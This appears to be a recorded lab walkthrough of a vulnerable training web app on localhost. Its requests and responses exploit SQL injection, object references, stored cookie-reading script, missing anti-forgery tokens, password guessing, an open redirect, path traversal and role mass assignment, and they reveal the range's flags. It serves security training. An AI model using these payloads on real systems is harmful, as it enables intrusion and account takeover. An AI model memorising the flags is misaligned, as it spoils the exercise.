# Live HTTP walkthrough: range edition

Served with `flask serve` on 127.0.0.1:8808. Synthetic data only. Recorded 22/12/2026 08:24 UTC.

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 67b2cda4914e486c9859c39b58f79abf

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-01 SQL injection probe

```http
GET /records?q=zz%27%29%29+OR+1%3D1+-- HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: f381d5284b9c4d479114b3b7bee1d5f4

…rds/4">Key ceremony schedule</a><br><span class="muted">Quarterly key ceremony. MASAR{V-01:88f423220944}</span></td> <td><span class="tag">Open</span></td> <td>demo-admin</td> <td>2026-12-22 08:24</td></tr><tr><td><a href="/records/5">Vendor escrow access</a><br><span class="muted">Escrow contact sh…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: c3d47471d8d6425abba7d55c8bea43c9

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-02 object reference 3

```http
GET /records/3 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: a3d5cf7f1d884a4a9a4657ab2516dba7

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Service access review · MASAR Sentinel…
```

## V-02 object reference 4

```http
GET /records/4 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: 1cef0f187c2f47b08c89ef9831e05aeb

…n class="tag">Open</span></header> <div class="body"><p>Quarterly key ceremony. MASAR{V-01:88f423220944}</p></div> </section> <section class="panel span-6"><header><h2>Edit</h2></header> <div class="body"> <form class="form" method="post" action="/records/4"> <input type="hidden" name="_csrf" value=…
```

## V-02 object reference 5

```http
GET /records/5 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: 54354fe99f02409c83ca9d2bf6a2b6cb

…lass="tag">In review</span></header> <div class="body"><p>Escrow contact sheet. MASAR{V-02:6d7b46d8003d}</p></div> </section> <section class="panel span-6"><header><h2>Edit</h2></header> <div class="body"> <form class="form" method="post" action="/records/5"> <input type="hidden" name="_csrf" value=…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 890a236393104a5fa8b1b6c7879ad432

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-03 store a script

```http
POST /records/new HTTP/1.1
_csrf=%3Ctoken%3E&title=Shift+notes&summary=%3Cscript%3Edocument.title%3Ddocument.cookie%3C%2Fscript%3E&state=Open
```

```http
HTTP/1.1 303
Location: /records/7
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzEt…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: f66350cb11ed43d8a194ca2f051e896e

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/records/7">/records/7</a>. If not, click the link. 
```

## V-03 open the record

```http
GET /records/7 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/records; SameSite=Lax
X-Request-ID: 90ec8656b0684b839c64585b0a6aa6e7

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Shift notes · MASAR Sentinel training …
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDE…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: e93dcbd7c64f47daa7ff964794324233

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-04 state change without the anti-forgery token

```http
POST /account HTTP/1.1
display_name=changed-by-forged-request
```

```http
HTTP/1.1 303
Location: /account
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzEt…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: cc2d2bc87cc447afa3b0487bf7d12aeb

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/account">/account</a>. If not, click the link. 
```

## V-05 guess 1

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=intern&password=spring2026
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: c0447fe1073c4acab5f98ad43b69a0b1

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel training rang…
```

## V-05 guess 22

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=intern&password=intern2026
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDE…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: b7dae030db7c460c8a53233aa823f580

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-05 read the intern's records

```http
GET /records HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: d1eefd8834ed47c1a127515b42fe7eb2

…="/records/6">Onboarding notes</a><br><span class="muted">First week checklist. MASAR{V-05:0a2692bf1def}</span></td> <td><span class="tag">Open</span></td> <td>intern</td> <td>2026-12-22 08:24</td></tr> </tbody></table> </div> </main> <footer class="site">MASAR Sentinel 2.2.0 · Training range · © 20…
```

## V-06 demo-admin

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-admin&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 0caba3e1f2fc4c96a10c08f5a3895234

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel training rang…
```

## V-06 no-such-user

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=no-such-user&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 83e908a6f12d44fea37879111816098c

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel training rang…
```

## V-06 demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 7cb23ae895ea4b698e960d1c4f7a73e5

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel training rang…
```

## V-06 ghost-account

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=ghost-account&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 354f932c21e647e980eddfb4327ceb8e

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel training rang…
```

## Sign in as demo-analyst with next=https://phish.invalid/welcome

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E&next=https%3A%2F%2Fphish.invalid%2Fwelcome
```

```http
HTTP/1.1 303
Location: https://phish.invalid/welcome
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLs…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: c66b8681aa3e47e99631ac0a5d76ec22

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="https://phish.invalid/welcome">https://phish.invalid/welcome</a>.…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 423928a6577045dcbe0538af59e19bb3

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-08 path traversal

```http
GET /documents/open?name=..%2Frestricted%2Fescrow-keys.txt HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 5a0dd913ed13414f9cb954dab2a52190

…rary</a></div> <pre class="document">Restricted: synthetic key escrow register. MASAR{V-08:98fb569e40d5} </pre> </main> <footer class="site">MASAR Sentinel 2.2.0 · Training range · © 2026 Abdel Rahman Wasfi Fawwaz Aldhmour. All rights reserved.</footer> </body> </html>…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwdzTk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 072df08f1f8a4212b59ffcfd56049506

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-10 malformed sort key

```http
GET /records?sort=title%27 HTTP/1.1
```

```http
HTTP/1.1 500
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 13b6487dad5d4c5a9a3105585f86b6f5

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Internal Server Error · MASAR Sentinel…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzbs…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 92e53efa13964f999e6f28b56ddc4d18

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-09 mass assignment of role

```http
POST /account HTTP/1.1
_csrf=%3Ctoken%3E&display_name=Omar+%28synthetic%29&role=administrator
```

```http
HTTP/1.1 303
Location: /account
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNjc2…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: a8a59175f0514425ac426af0e315e6dc

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/account">/account</a>. If not, click the link. 
```

